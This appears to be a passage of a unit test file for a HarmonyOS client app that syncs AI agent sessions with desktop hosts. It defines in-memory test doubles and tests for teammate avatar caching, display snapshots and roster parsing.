import { SplitHandleHapticGate, splitHandleAtThreshold, splitHandlePath, splitHandlePreviewProgress, splitHandleStep } from '../main/ets/components/common/SplitHandleInteraction';
import { describe, it, expect } from '@ohos/hypium';
import { parseOrcaWorkers } from '../main/ets/core/tasks/OrcaCollaboration';
import { AvatarFiles } from '../main/ets/core/tasks/TeammateAvatarFiles';
import { mergeTeammateDisplay, TeammateDisplayCache, TeammateDisplaySnapshot } from '../main/ets/core/tasks/TeammateDisplayCache';
import { parseTeammateRoster, TeammateRosterEntry } from '../main/ets/core/tasks/TeammateRoster';
import {
  classifyCompanionCreateFailure, companionCreatedId, normalizeTeammateName, parseCompanionCreateForm,
} from '../main/ets/core/tasks/CompanionCreate';
import {
  parseMessage,
  parseSession,
  readAny,
  readBool,
  readNum,
  readObj,
  readStr,
  recordOrEmpty,
  safeErrorMessage,
  DeviceView,
  RemoteMessage,
  RemoteSession,
  sessionListActivityAt,
  sortMessagesAsc,
} from '../main/ets/core/tasks/TaskModels';
import {
  RemoteImageRef,
  composerAttachmentRenderKey,
  createComposerAttachmentLocalId,
} from '../main/ets/core/attachments/AttachmentModels';
import {
  isRetryablePresignStatus,
  isUploadRevisionCurrent,
  uploadExtForName,
} from '../main/ets/core/attachments/AttachmentUpload';
import { renameForImagePreprocess } from '../main/ets/core/attachments/ImagePreprocess';
import { parseGoalModeState } from '../main/ets/core/goals/GoalModels';
import { GoalStore } from '../main/ets/core/goals/GoalStore';
import {
  shouldAutoCollapseUserMessage,
  collapsedUserMessageLineLimit,
  toolResultHasError,
  buildRenderItems,
  withoutActiveErrorRow,
  RenderItem,
  RenderToolGroupItem,
  RenderToolItem,
  RenderToolMediaItem,
  RenderTodoCardItem,
  RenderTodoItem,
  RenderAgentTaskItem,
  RenderSubagentGroupItem,
  RenderThinkingItem,
  RenderWorkGroupItem,
  RenderMessageItem,
  contentPreview,
  todoCardContentSignature,
  todoCardIndexAtRankFromTail,
  todoCardRankFromTail,
  findTodoPlanInsertions,
  latestTaskPlanWindowResolved,
  applyCodexPlanSnapshotOnDone,
  markCodexPlanTurnFailed,
  planRowSealed,
  planRowTurnFailed,
  parseThinkingPresentation,
  shouldSplitToolGroup,
  turnFinalAssistantIds,
  placeAnsweredAsyncQuestionsAtReplies,
} from '../main/ets/core/messages/MessageRender';
import {
  AskQuestionHistoryItem, AskUserHistoryCard, answeredAsyncQuestionRequestId, askUserFollowUpClientId,
  buildAskUserFollowUpIndex, classifyAskUserContent, formatAsyncQuestionSupplement, parseRecommendedOptionLabel,
} from '../main/ets/core/interactions/AskUserQuestions';
import {
  workExplorationSummary,
  workGroupHasHiddenRows,
  workPreviewRows,
} from '../main/ets/core/messages/WorkGroupPresentation';
import {
  AgentTaskUpdate,
  deriveAgentTaskStatus,
} from '../main/ets/core/messages/AgentTaskStore';
import {
  findSubagentGroupByKey,
  subagentStatusLabel,
} from '../main/ets/core/messages/SubagentDetailPresentation';
import {
  findMessageSearchHits,
  messageSearchPagingPresentation,
  nextMessageSearchIndex,
  reconcileMessageSearchIndex,
} from '../main/ets/core/messages/MessageSearch';
import { projectToolUseActions } from '../main/ets/core/messages/ToolUsePresentation';
import {
  AuthoritativeEmptyDeferrals,
  buildAgentUserContent,
  buildPersistedUserContent,
  MessageStore,
  RewindPreview,
  oldestMessageCursor,
  TEXT_DELTA_BATCH_INTERVAL_MS,
  preferIncomingCreatedMessage,
  reconcileDeferredAuthoritativeEmptyMessages,
  shouldDeferAuthoritativeEmptyWindow,
  shouldPreserveCachedMessagesForAuthoritativeEmpty,
} from '../main/ets/core/messages/MessageStore';
import { compactBoundaryTitle, formatCompactTokens } from '../main/ets/core/messages/SystemCardPresentation';
import {
  CachedSessionMessages,
  MAX_CACHED_MESSAGE_SESSIONS,
  MAX_CACHED_SESSION_MESSAGES,
  normalizeSessionCacheMessages,
  parseSessionMessageSnapshot,
  serializeSessionMessageSnapshot,
} from '../main/ets/core/messages/SessionMessageCacheStore';
import {
  formatSessionActivityElapsed,
  sessionActivityElapsedMs,
  sessionActivityMetrics,
} from '../main/ets/core/messages/SessionActivityPresentation';
import {
  generationStatusLabel,
  SessionGenerationStatus,
} from '../main/ets/core/messages/GenerationStatus';
import {
  attachmentDisplayName,
  compareTaskListLabels,
  compareTaskSessionsForList,
  deriveOptimisticSessionTitle,
  projectTaskListEntries, taskEntriesForDeviceScope, homeTeammates, homeTeammateKey, homeTeammateTask,
  TaskListEntry,
  resolveTaskRightStatus,
  taskActivityAt,
  taskDisplayTitle,
  taskIsAutomation,
  taskListCategory,
  taskListEntryPresentationState,
  taskListShouldShowFloatingBarAtBoundary,
  stableTaskKeys,
  taskPreviewText,
  taskProjectKey,
  taskProjectName,
  taskRelativeTime,
  taskVisibleInTaskList,
  taskVisibleOnHome,
} from '../main/ets/pages/TaskListPresentation';
import {
  parseTaskListPreferences,
  serializeTaskListPreferences,
  TaskListPreferences,
} from '../main/ets/core/tasks/TaskListPreferenceStore';
import {
  cancelTaskSplitRouteSelection,
  consumeTaskSplitRouteSelection,
  TASK_SPLIT_HANDOFF_TTL_MS,
  TaskSplitDetailPresentation,
  effectiveTaskSafeWindow,
  handoffTaskSplitRouteSelection,
  isWideSingleTaskPane,
  isWideTaskLayout,
  orcaLeadPaneWidth,
  taskDetailKeyboardInset,
  TaskHeaderTitleSpace,
  taskPaneLayout,
  taskSplitDrag,
} from '../main/ets/pages/TaskSplitLayout';
import { taskViewportSideInset, taskWindowEdgeDepth } from '../main/ets/pages/TaskWindowSideInsets';

import {
  groupInlineTokens,
  groupMarkdownSelectableBlocks,
  parseMarkdown,
  tokenizeInline,
} from '../main/ets/core/messages/MarkdownParser';
import {
  sanitizeInternalOutput,
  sanitizeStreamingOutput,
} from '../main/ets/core/messages/InternalOutputSanitizer';
import {
  formatToolResultCompactionBytes,
  parseToolResultCompactionMarker,
  toolResultCompactionPreview,
} from '../main/ets/core/messages/ToolResultCompaction';
import {
  clipBareHttpAutolinkText,
  findBareHttpAutolinkAt,
} from '../main/ets/core/messages/UrlTextBoundary';
import {
  buildVoiceDictionaryEntryViews,
  isFresherVoiceDictionarySnapshot,
  parseVoiceDictionarySnapshot,
  VoiceDictionarySnapshot,
} from '../main/ets/core/messages/VoiceDictionaryStore';
import { tokenizeThinkingText } from '../main/ets/core/messages/ThinkingTextParser';
import { buildMarkdownTableColumnWidths } from '../main/ets/core/messages/MarkdownTableLayout';
import {
  appendAutoResumePendingMessage,
  deriveAutoResumePresentation,
  summarizeAutoResumeError,
} from '../main/ets/core/messages/AutoResumePresentation';
import {
  InputQueueStore,
  pendingQueueBubbleRenderKey,
  pendingInputPhase,
  parseInputProjection,
  parseQueuedInputItem,
} from '../main/ets/core/messages/InputQueueStore';
import {
  ComposerDraftStore,
  composerDraftScopeKey,
  composerDraftStorageKey,
  shouldApplyComposerDraftRead,
} from '../main/ets/core/messages/ComposerDraftStore';
import { SecureStore } from '../main/ets/core/storage/SecureStore';
import {
  freezeShareProjection,
  isShareableMessageKind,
  isShareableRenderType,
  planShareSegments,
  SHARE_IMAGE_SAFETY_MARGIN_PX,
  SHARE_MAX_IMAGE_EDGE_PX,
  SHARE_MAX_SEGMENTS,
  shareImageFileName,
  shareSegmentStartIndices,
  shareSegmentStartIndicesByHeight,
} from '../main/ets/core/sharing/ConversationShareProjection';
import {
  SHARE_STAGE_FAILED,
  SHARE_STAGE_IDLE,
  SHARE_STAGE_PREVIEW,
  SHARE_STAGE_RENDERING,
  SHARE_STAGE_SHARING,
  ShareFlowState,
  shareFlowBusy,
} from '../main/ets/core/sharing/ShareResourceLifecycle';
import {
  SecurityObservabilityAdapter,
  SecurityObservabilitySink,
} from '../main/ets/core/observability/SecurityObservabilityAdapter';
import {
  getSystemFontSizeScale,
  setSystemFontSizeScale,
  uiScaledMaxWidth,
} from '../main/ets/components/UiKit';
import {
  classifySessionRetention,
  hasProtectedMessageRow,
  isProtectedMessageRow,
  pushAuthorityAccepted,
  REGULAR_GLOBAL_MESSAGE_BYTES_BUDGET,
  RetentionCandidate,
  selectRegularBudgetEvictions,
  trimMessageWindow,
} from '../main/ets/core/messages/MessageRetentionPolicy';
import {
  ComposerDocument,
  composerDocumentProjectedText,
  projectSlashCommandsInText,
  SerializedComposerDocument,
  slashCommandDisplayLabel,
  textComposerDocument,
} from '../main/ets/core/messages/ComposerDocument';
import {
  MessageEditRewindOptions, commitMessageEditRewind, lastUserMessageClientId, mergeMessageEditDraft, messageEditErrorKey,
  messageEditRollbackHint,
} from '../main/ets/core/messages/MessageEdit';
import {
  extendCoverageEarlier,
  MessageWindowCoverage,
  reconcileLatestMessageWindow,
} from '../main/ets/core/messages/HistoryWindowCoverage';
import {
  historyRetryLimits,
  isPayloadTooLargeError,
  shouldInferOlderMessagesFromCount,
  shouldKeepOlderMessagesAffordance,
} from '../main/ets/core/messages/MessagePaging';
import {
  computeReconnectDelayMs,
  DlChannels,
  Envelope,
  expandMakerEventBatchPayload,
  RECONNECT_CONGESTION_STABLE_RESET_MS,
  RECONNECT_STABLE_RESET_MS,
  ReconnectStability,
} from '../main/ets/core/device-link/DlProtocol';
import {
  assertInvokeSucceeded,
  DlError,
  DlClient,
  DlClientOptions,
  DlInvokeOptions,
  isSafeUnsentDlError,
} from '../main/ets/core/device-link/DlClient';
import {
  ComposerModelOption,
  groupComposerModelOptions,
  parseChoiceOptions,
  parseModelOptions,
  parseModelVisibilityOverrides,
  parseProviderModelOptions,
  reconcileModelEffort,
  resolveNewSessionDefaultModel,
  selectedPermissionModeLabel,
} from '../main/ets/core/ComposerCatalog';
import { SessionMetaPatch, TaskStore } from '../main/ets/core/tasks/TaskStore';
import {
  listTaskSearchProjects,
  mergeTaskSearchPages,
  normalizeTaskSearchWorkingDir,
  parseTaskSearchResponse,
  remoteTaskSearchIgnoredWorkingDirs,
  searchCachedTaskSessions,
  TaskSearchFilters,
  TaskSearchOrigin,
  TaskSearchRequest,
  TaskSearchStore,
} from '../main/ets/core/tasks/TaskSearchStore';
import {
  normalizeTaskProjectPath,
  parseTaskProjectOrderSnapshot,
  reconcileTaskProjectOrder,
  reorderVisibleTaskProjectOrder,
  SIDEBAR_GET_PROJECT_ORDER,
  TaskProjectOrderStore,
  taskProjectOrderKey,
  taskProjectOrderKeysFromHost,
} from '../main/ets/core/tasks/TaskProjectOrderStore';
import { ShareSelectionStore } from '../main/ets/core/sharing/ShareSelectionStore';
import {
  TASK_LIST_RECONCILE_INTERVAL_MS,
  TaskListReconcileBackoff,
} from '../main/ets/core/tasks/TaskListReconcilePolicy';
import {
  CachedTaskListDevice,
  parseTaskListSnapshot,
  serializeTaskListSnapshot,
} from '../main/ets/core/tasks/TaskListSnapshotStore';
import {
  COMPOSER_SCROLL_ACTION_HIDE,
  COMPOSER_SCROLL_ACTION_NONE,
  COMPOSER_SCROLL_ACTION_SHOW,
  firstVisibleMessageRenderIndex,
  taskSplitPresentationFor,
  workerPaneIntentAfterChange,
  flushStableSplitDrafts,
  composerEditingBodyLimit,
  FOLLOW_LATEST_RETRY_DELAYS,
  HISTORY_PREFETCH_MIN_DISTANCE,
  HISTORY_PREFETCH_VIEWPORTS,
  historyPrefetchDistance,
  INITIAL_HISTORY_AUTOFILL_PAGES,
  isNearHistoryStart,
  messageListBottomIndex,
  messageListItemPresentationState,
  messageListRenderNodeKey,
  shouldAutoLoadEarlier,
  shouldTakeOverTail,
  updateComposerScrollVisibility,
} from '../main/ets/pages/TaskScrollState';
import {
  isTextFileReference,
  splitFileReferenceLocation,
} from '../main/ets/core/files/FileReference';
import {
  decideNewSessionRecoveryAction,
  exactNewSessionRecord,
  isTransientNewSessionError,
  shouldBlockNewSessionRemoteOperation,
} from '../main/ets/core/tasks/NewSessionCreationStore';
import {
  askOptionPresentations,
  buildPlanReviewEvidence,
  buildPermissionDecision,
  permissionCanAlwaysAllow,
  permissionRiskSummary,
  permissionAutoReviewUnavailableNotice,
  pendingInteractionsBlockRemoteComposer,
  interactionKindLabel,
  interactionPriority,
  sessionScopedPermissionSuggestions,
  sortPendingInteractions,
} from '../main/ets/core/interactions/InteractionPresentation';
import {
  AskUserDraft,
  InteractionStore,
  PendingInteraction,
} from '../main/ets/core/interactions/InteractionStore';

function planToolMessage(
  id: string,
  toolName: string,
  input: Record<string, Object>,
  useId: string,
): RemoteMessage {
  const message = new RemoteMessage();
  message.id = id;
  message.clientId = id;
  message.role = 'tool_use';
  message.toolUseId = useId;
  const content: Record<string, Object> = {};
  content['toolUseId'] = useId;
  content['toolName'] = toolName;
  content['input'] = input;
  message.content = content;
  return message;
}

function planToolResult(id: string, useId: string, text: string): RemoteMessage {
  const message = new RemoteMessage();
  message.id = id;
  message.clientId = id;
  message.role = 'tool_result';
  message.toolUseId = useId;
  const content: Record<string, Object> = {};
  content['toolUseId'] = useId;
  content['text'] = text;
  message.content = content;
  return message;
}

function budgetCandidate(
  sessionId: string,
  rowCount: number,
  bytes: number,
  accessOrder: number,
  leased: boolean,
  hasProtectedRows: boolean,
): RetentionCandidate {
  const candidate = new RetentionCandidate();
  candidate.sessionId = sessionId;
  candidate.rowCount = rowCount;
  candidate.bytes = bytes;
  candidate.accessOrder = accessOrder;
  candidate.leased = leased;
  candidate.hasProtectedRows = hasProtectedRows;
  return candidate;
}

function userBoundary(id: string): RemoteMessage {
  const message = new RemoteMessage();
  message.id = id;
  message.clientId = id;
  message.role = 'user';
  message.content = id;
  return message;
}

/** 观测 sink 测试替身：ArkTS 不允许接口对象字面量，用具名类实现。 */
class MemoryAvatarFiles implements AvatarFiles {
  values: Map<string, string> = new Map();
  lookup(key: string): string { return this.values.get(key) ?? ''; }
  store(key: string, source: string): string {
    this.values.set(key, source);
    return source;
  }
  remove(key: string): void { this.values.delete(key); }
  clear(): void { this.values.clear(); }
}

class RecordingObservabilitySink implements SecurityObservabilitySink {
  bound: string[] = [];
  cleared: number = 0;

  bindUser(userId: string): void {
    this.bound.push(userId);
  }

  clearUser(): void {
    this.cleared += 1;
  }
}

/** 始终抛错的 sink：验证观测失败不会影响认证流程。 */
class ThrowingObservabilitySink implements SecurityObservabilitySink {
  bindUser(userId: string): void {
    throw new Error('sdk-failure');
  }

  clearUser(): void {
    throw new Error('sdk-failure');
  }
}

/** 草稿持久化测试替身；不触碰真实 preferences，也不写入设备凭证。 */
class MemorySecureStore extends SecureStore {
  values: Map<string, string> = new Map();

  async get(key: string, defaultValue: string): Promise<string> {
    return this.values.get(key) ?? defaultValue;
  }

  async set(key: string, value: string): Promise<void> {
    this.values.set(key, value);
  }

  async remove(key: string): Promise<void> {
    this.values.delete(key);
  }
}

class DeferredEnvelope {
  promise: Promise<Envelope>;
  private resolver: ((value: Envelope) => void) | undefined = undefined;

  constructor() {
    this.promise = new Promise<Envelope>((resolve) => {
      this.resolver = resolve;
    });
  }

  resolve(value: Envelope): void {
    const resolver = this.resolver;
    if (resolver === undefined) return;
    this.resolver = undefined;
    resolver(value);
  }
}

function successfulInvokeEnvelope(result: Object | undefined): Envelope {
  const payload: Record<string, Object> = {};
  payload['ok'] = true;
  if (result !== undefined) payload['result'] = result;
  const envelope = new Envelope();
  envelope.payload = payload;
  return envelope;
}

/** 只覆盖恢复测试所需的调用；不启动真实 WebSocket 或改变设备状态。 */
class RecoveryTestClient extends DlClient {
  private historyCalls: number = 0;
  private historyStartResolver: (() => void) | undefined = undefined;
  historyStarted: Promise<void>;
  staleHistory: DeferredEnvelope = new DeferredEnvelope();

  constructor() {
    super(new DlClientOptions());
    this.historyStarted = new Promise<void>((resolve) => {
      this.historyStartResolver = resolve;
    });
  }

  async subscribe(deviceId: string, topics: string[], timeoutMs: number = 0): Promise<Envelope> {
    return successfulInvokeEnvelope(undefined);
  }

  async unsubscribe(deviceId: string, topics: string[], timeoutMs: number = 0): Promise<Envelope> {
    return successfulInvokeEnvelope(undefined);
  }

  invoke(deviceId: string, options: DlInvokeOptions): Promise<Envelope> {
    if (options.channel !== 'local-db:messages:list') {
      return Promise.resolve(successfulInvokeEnvelope(false));
    }
    this.historyCalls += 1;
    if (this.historyCalls === 1) {
      return Promise.resolve(successfulInvokeEnvelope([]));
    }
    const resolver = this.historyStartResolver;
    if (resolver !== undefined) {
      this.historyStartResolver = undefined;
      resolver();
    }
    return this.staleHistory.promise;
  }
}

class OversizedHistoryTestClient extends RecoveryTestClient {
  limits: number[] = [];
  cursors: string[] = [];
  onOversized: () => void = (): void => {};

  static row(id: string, minute: string): Record<string, Object> {
    const row: Record<string, Object> = {};
    row['id'] = id;
    row['clientId'] = id;
    row['sessionId'] = 'paging-session';
    row['role'] = 'assistant';
    row['content'] = id;
    row['createdAt'] = '2026-08-27T11:' + minute + ':00.000Z';
    return row;
  }

  invoke(_deviceId: string, options: DlInvokeOptions): Promise<Envelope> {
    if (options.channel !== 'local-db:messages:list') return Promise.resolve(successfulInvokeEnvelope(false));
    const params = options.args[1] as Record<string, Object>;
    this.limits.push(params['limit'] as number);
    this.cursors.push((params['before'] as string | undefined) ?? '');
    if (this.limits.length === 1) {
      const row = OversizedHistoryTestClient.row('initial', '10');
      const meta: Record<string, Object> = {};
      meta['remoteRowsTrimmed'] = true;
      row['agentMeta'] = meta;
      return Promise.resolve(successfulInvokeEnvelope([row]));
    }
    if (this.limits.length === 2) {
      this.onOversized();
      return Promise.reject(new DlError('PAYLOAD_TOO_LARGE', 'PAYLOAD_TOO_LARGE'));
    }
    return Promise.resolve(successfulInvokeEnvelope([OversizedHistoryTestClient.row('older', '05')]));
  }
}

/** 只覆盖消息设备切换测试所需的空历史响应；不连接真实 WebSocket。 */
class EmptyHistoryTestClient extends DlClient {
  constructor() {
    super(new DlClientOptions());
  }

  async subscribe(deviceId: string, topics: string[], timeoutMs: number = 0): Promise<Envelope> {
    return successfulInvokeEnvelope(undefined);
  }

  async unsubscribe(deviceId: string, topics: string[], timeoutMs: number = 0): Promise<Envelope> {
    return successfulInvokeEnvelope(undefined);
  }

  invoke(deviceId: string, options: DlInvokeOptions): Promise<Envelope> {
    return Promise.resolve(successfulInvokeEnvelope([]));
  }
}

/** 只覆盖消息深链定位切换设备测试所需的延迟 around 响应。 */
class DeferredAroundTestClient extends DlClient {
  aroundResponse: DeferredEnvelope = new DeferredEnvelope();
  aroundStarted: Promise<void>;
  private aroundStartResolver: (() => void) | undefined = undefined;

  constructor() {
    super(new DlClientOptions());
    this.aroundStarted = new Promise<void>((resolve) => {
      this.aroundStartResolver = resolve;
    });
  }

  async subscribe(deviceId: string, topics: string[], timeoutMs: number = 0): Promise<Envelope> {
    return successfulInvokeEnvelope(undefined);
  }

  async unsubscribe(deviceId: string, topics: string[], timeoutMs: number = 0): Promise<Envelope> {
    return successfulInvokeEnvelope(undefined);
  }

  invoke(deviceId: string, options: DlInvokeOptions): Promise<Envelope> {
    if (options.channel === 'local-db:messages:around-client-id') {
      const resolver = this.aroundStartResolver;
      if (resolver !== undefined) {
        this.aroundStartResolver = undefined;
        resolver();
      }
      return this.aroundResponse.promise;
    }
    return Promise.resolve(successfulInvokeEnvelope([]));
  }
}

/** 只覆盖 maker:list-active 恢复测试所需的调用；不连接真实设备。 */
class ActiveSnapshotTestClient extends DlClient {
  activeCalls: number = 0;
  activeResponse: DeferredEnvelope = new DeferredEnvelope();

  constructor() {
    super(new DlClientOptions());
  }

  invoke(deviceId: string, options: DlInvokeOptions): Promise<Envelope> {
    if (options.channel === 'maker:list-active') {
      this.activeCalls += 1;
      return this.activeResponse.promise;
    }
    return Promise.resolve(successfulInvokeEnvelope([]));
  }
}

class RenameSnapshotTestClient extends DlClient {
  write: DeferredEnvelope = new DeferredEnvelope();
  list: DeferredEnvelope = new DeferredEnvelope();

  constructor() {
    super(new DlClientOptions());
  }

  invoke(_deviceId: string, options: DlInvokeOptions): Promise<Envelope> {
    if (options.channel === 'local-db:sessions:patch-meta') return this.write.promise;
    if (options.channel === DlChannels.SESSIONS_LIST) return this.list.promise;
    return Promise.resolve(successfulInvokeEnvelope([]));
  }
}

class TeammateSessionTestClient extends DlClient {
  constructor() {
    super(new DlClientOptions());
  }

  invoke(_deviceId: string, options: DlInvokeOptions): Promise<Envelope> {
    if (options.channel === DlChannels.SESSIONS_GET) {
      const session: Record<string, Object> = {};
      session['id'] = 'main';
      session['source'] = 'bot';
      session['workingDir'] = '/buddy';
      return Promise.resolve(successfulInvokeEnvelope(session));
    }
    return Promise.resolve(successfulInvokeEnvelope([]));
  }
}

/** 旧 Desktop 搜索 channel 回退测试替身：明确返回错误码而不是拼在 message 中。 */
class LegacyTaskSearchTestClient extends DlClient {
  channels: string[] = [];
  private readonly rejectWithPlainCode: boolean;
  private readonly rejectWithCyclicError: boolean;
  private readonly rejectWithUndefinedError: boolean;

  constructor(
    rejectWithPlainCode: boolean = false,
    rejectWithCyclicError: boolean = false,
    rejectWithUndefinedError: boolean = false,
  ) {
    super(new DlClientOptions());
    this.rejectWithPlainCode = rejectWithPlainCode;
    this.rejectWithCyclicError = rejectWithCyclicError;
    this.rejectWithUndefinedError = rejectWithUndefinedError;
  }

  invoke(deviceId: string, options: DlInvokeOptions): Promise<Envelope> {
    this.channels.push(options.channel);
    if (options.channel === DlChannels.CONVERSATIONS_SEARCH) {
      if (this.rejectWithCyclicError) {
        const error: Record<string, Object> = {};
        error['self'] = error;
        return Promise.reject(error);
      }
      if (this.rejectWithUndefinedError) return Promise.reject(undefined);
      if (this.rejectWithPlainCode) {
        const error: Record<string, Object> = {};
        error['code'] = 'CHANNEL_NOT_ALLOWED';
        return Promise.reject(error);
      }
      return Promise.reject(new DlError('CHANNEL_NOT_ALLOWED', 'search channel is unavailable'));
    }
    if (options.channel === DlChannels.SESSIONS_LIST) {
      return Promise.resolve(successfulInvokeEnvelope([
        searchSession('legacy-hit', 'Legacy search task', '/repo', 'legacy body'),
      ]));
    }
    return Promise.resolve(successfulInvokeEnvelope([]));
  }
}

/** 旧 Desktop 项目顺序 channel 回退测试替身：错误码可能是普通对象字段。 */
class LegacyTaskProjectOrderTestClient extends DlClient {
  channels: string[] = [];
  private readonly rejectWithUndefinedError: boolean;

  constructor(rejectWithUndefinedError: boolean = false) {
    super(new DlClientOptions());
    this.rejectWithUndefinedError = rejectWithUndefinedError;
  }

  invoke(deviceId: string, options: DlInvokeOptions): Promise<Envelope> {
    this.channels.push(options.channel);
    if (options.channel === SIDEBAR_GET_PROJECT_ORDER) {
      if (this.rejectWithUndefinedError) return Promise.reject(undefined);
      const error: Record<string, Object> = {};
      error['code'] = 'CHANNEL_NOT_ALLOWED';
      return Promise.reject(error);
    }
    return Promise.resolve(successfulInvokeEnvelope([]));
  }
}

function searchSession(
  id: string,
  title: string,
  workingDir: string,
  preview: string,
): RemoteSession {
  const session = new RemoteSession();
  session.id = id;
  session.title = title;
  session.workingDir = workingDir;
  session.preview = preview;
  session.workspaceKind = 'project';
  session.agentKind = 'cc';
  session.status = 'active';
  session.updatedAt = '2026-08-26T00:00:00.000Z';
  session.userSendAt = session.updatedAt;
  return session;
}

export default function localUnitTest() {
  describe('teammateAndOrcaProjection', () => {
    // Unit regression for cold home display: existing roster parsing never exercises disk or multi-host reconciliation.
    // One cached image, the same bot ID on two computers, and an authoritative empty response are enough.
    it('shares the avatar after link acceptance and restores large files only for their owner', 0, async () => {
      const media = 'cindy-media://blobs/' + 'a'.repeat(64) + '.png';
      const raster = 'data:image/png;base64,' + 'AAAA'.repeat(32769);
      const files = new MemoryAvatarFiles();
      let reads = 0;
      const fetch = async (): Promise<string> => ++reads === 1 ? '' : raster;
      const cache = new TeammateDisplayCache(fetch, files);
      cache.setScope('a');
      let left = '', right = '';
      cache.watchAvatar('device', media, (value: string): void => { left = value; });
      cache.watchAvatar('device', media, (value: string): void => { right = value; });
      await cache.loadAvatar('device', media);
      expect(left).assertEqual('');
      await cache.linkOpened('device');
      expect(left === raster && right === raster).assertTrue();
      expect(reads).assertEqual(2);
      const restart = new TeammateDisplayCache(fetch, files);
      restart.setScope('a');
      let restored = '';
      restart.watchAvatar('device', media, (value: string): void => { restored = value; });
      expect(restored === raster).assertTrue();
      restart.forgetAvatar('device', media);
      expect(restored).assertEqual('');
      expect(files.values.size).assertEqual(0);
      await restart.loadAvatar('device', media);
      expect(restored === raster).assertTrue();
      restart.setScope('b');
      restart.watchAvatar('device', media, (value: string): void => { restored = value; });
      expect(restored).assertEqual('');
      await restart.clear();
      expect(files.values.size).assertEqual(0);
    });

    it('shares one decode retry across listeners and scrolling until the link reopens', 0, async () => {
      const media = 'cindy-media://blobs/' + 'a'.repeat(64) + '.png';
      let reads = 0;
      const cache = new TeammateDisplayCache(async (): Promise<string> => {
        reads++;
        return 'data:image/png;base64,AA==';
      }, new MemoryAvatarFiles());
      cache.setScope('a');
      let shown = '';
      const show = (source: string): void => { shown = source; };
      const left = cache.watchAvatar('device', media, show);
      const right = cache.watchAvatar('device', media, (): void => {});
      await cache.loadAvatar('device', media);
      await cache.avatarDecodeFailed('device', media, true);
      expect(reads).assertEqual(2);
      await cache.avatarDecodeFailed('device', media, true);
      left();
      right();
      cache.watchAvatar('device', media, show);
      await cache.loadAvatar('device', media);
      expect(reads).assertEqual(2);
      expect(shown).assertEqual('');
      await cache.linkOpened('device');
      await cache.avatarDecodeFailed('device', media, true);
      expect(reads).assertEqual(4);
      expect(shown).assertEqual('data:image/png;base64,AA==');
    });

    it('persists an unobserved avatar read only while its original scope owns it', 0, async () => {
      const media = 'cindy-media://blobs/' + 'a'.repeat(64) + '.png';
      const raster = 'data:image/png;base64,AA==';
      const files = new MemoryAvatarFiles();
      const cache = new TeammateDisplayCache(async (): Promise<string> => raster, files);
      cache.setScope('a');
      const leave = cache.watchAvatar('device', media, (): void => {});
      const pending = cache.loadAvatar('device', media);
      leave();
      await pending;
      expect(files.values.size).assertEqual(1);
      let restored = '';
      cache.watchAvatar('device', media, (source: string): void => { restored = source; });
      expect(restored).assertEqual(raster);
      const stop = cache.watchAvatar('other', media, (): void => {});
      const late = cache.loadAvatar('other', media);
      stop();
      cache.setScope('b');
      await late;
      expect(files.values.size).assertEqual(1);
    });

    it('ignores the previous media read after a companion changes its avatar', 0, async () => {
      const old = 'cindy-media://blobs/' + 'a'.repeat(64) + '.png';
      const current = 'cindy-media://blobs/' + 'b'.repeat(64) + '.png';
      let finish = (_source: string): void => {};
      const pending = new Promise<string>((resolve): void => { finish = resolve; });
      const files = new MemoryAvatarFiles();
      const cache = new TeammateDisplayCache((_device: string, ref: string): Promise<string> =>
        ref === old ? pending : Promise.resolve('data:image/png;base64,AA=='), files);
      cache.setScope('a');
      const row = new TeammateRosterEntry();
      row.deviceId = 'device';
      row.avatarKind = 'media';
      row.avatarValue = old;
      cache.replaceDevice('device', [row]);
      let shown = '';
      const show = (value: string): void => { shown = value; };
      cache.watchAvatar('device', old, show);
      const late = cache.loadAvatar('device', old);
      const next = new TeammateRosterEntry();
      next.deviceId = 'device';
      next.avatarKind = 'media';
      next.avatarValue = current;
      cache.replaceDevice('device', [next]);
      cache.watchAvatar('device', current, show);
      await cache.loadAvatar('device', current);
      finish('data:image/png;base64,AQ==');
      await late;
      expect(shown).assertEqual('data:image/png;base64,AA==');
      expect(files.values.size).assertEqual(1);
      cache.replaceDevice('device', []);
      expect(shown).assertEqual('');
      expect(files.values.size).assertEqual(0);
    });

    it('restores a scoped display snapshot and replaces only the host that answered', 0, () => {
      const media = 'cindy-media://blobs/' + 'a'.repeat(64) + '.png';
      const raster = 'data:image/png;base64,AA==';
      const a = new TeammateRosterEntry();
      a.deviceId = 'a';
      a.id = 'same-id';
      a.session.id = 'main-a';
      a.avatarKind = 'media';
      a.avatarValue = media;
      a.avatarFallback = 'A';
      a.running = true;
      const b = new TeammateRosterEntry();
      b.deviceId = 'b';
      b.id = a.id;
      b.session.id = 'main-b';
      b.timestamp = 20;
      const snapshot = new TeammateDisplaySnapshot();
      snapshot.rows = mergeTeammateDisplay([a], 'b', [b, b]);
      expect(snapshot.putAvatar('a', media, 'https://example.invalid/signed')).assertFalse();
      expect(snapshot.putAvatar('a', media, raster)).assertTrue();
      const raw = snapshot.encode('account-a');
      expect(TeammateDisplaySnapshot.decode(raw, 'account-b').rows.length).assertEqual(0);
      const restored = TeammateDisplaySnapshot.decode(raw, 'account-a');
      expect(restored.rows.length).assertEqual(2);
      expect(restored.rows[0].deviceId).assertEqual('b');
      expect(restored.rows[1].running).assertFalse();
      expect(restored.rows[1].avatarFallback).assertEqual('A');
      expect(restored.avatars.get(JSON.stringify(['a', media]))?.source ?? '').assertEqual(raster);
      const next = mergeTeammateDisplay(restored.rows, 'b', []);
      expect(next.length).assertEqual(1);
      expect(next[0] === restored.rows[1]).assertTrue();
    });

    // Unit coverage for the host roster projection. A running phase must survive parsing even without generation details.
    it('reads the partner conversation, read cursor and running phase from the host roster', 0, () => {
      const rows = parseTeammateRoster(JSON.parse('{"items":[{"ref":{"collectionId":"teammates",'
        + '"kind":"bot","id":"buddy"},"display":{"title":"Sora","lastReadAt":20,"lastReplyAt":20,'
        + '"teammateActivity":{"phase":"running"}},"links":[{"rel":"conversation",'
        + '"target":{"kind":"session","sessionId":"main"}}]}]}') as Object, 'desktop');
      expect(rows.length).assertEqual(1);
      expect(rows[0].session.id).assertEqual('main');
      expect(rows[0].deviceId).assertEqual('desktop');
      expect(rows[0].name).assertEqual('Sora');
      expect(rows[0].readAt).assertEqual(20);
      expect(rows[0].replyAt).assertEqual(20);
      expect(rows[0].running).assertTrue();
    });

    // 新建伙伴表单解析（契约：apps/desktop/src/main/localDb/ipc/botRemoteEditors.ts id==='create'）。
    // 能力判定决定按钮能否提交：旧版/禁用/多出字段的电脑必须显示「不支持」，没有默认模型必须禁止提交，
    // 否则会提交注定失败的请求。相邻测试只覆盖列表解析。unit tier，纯函数。
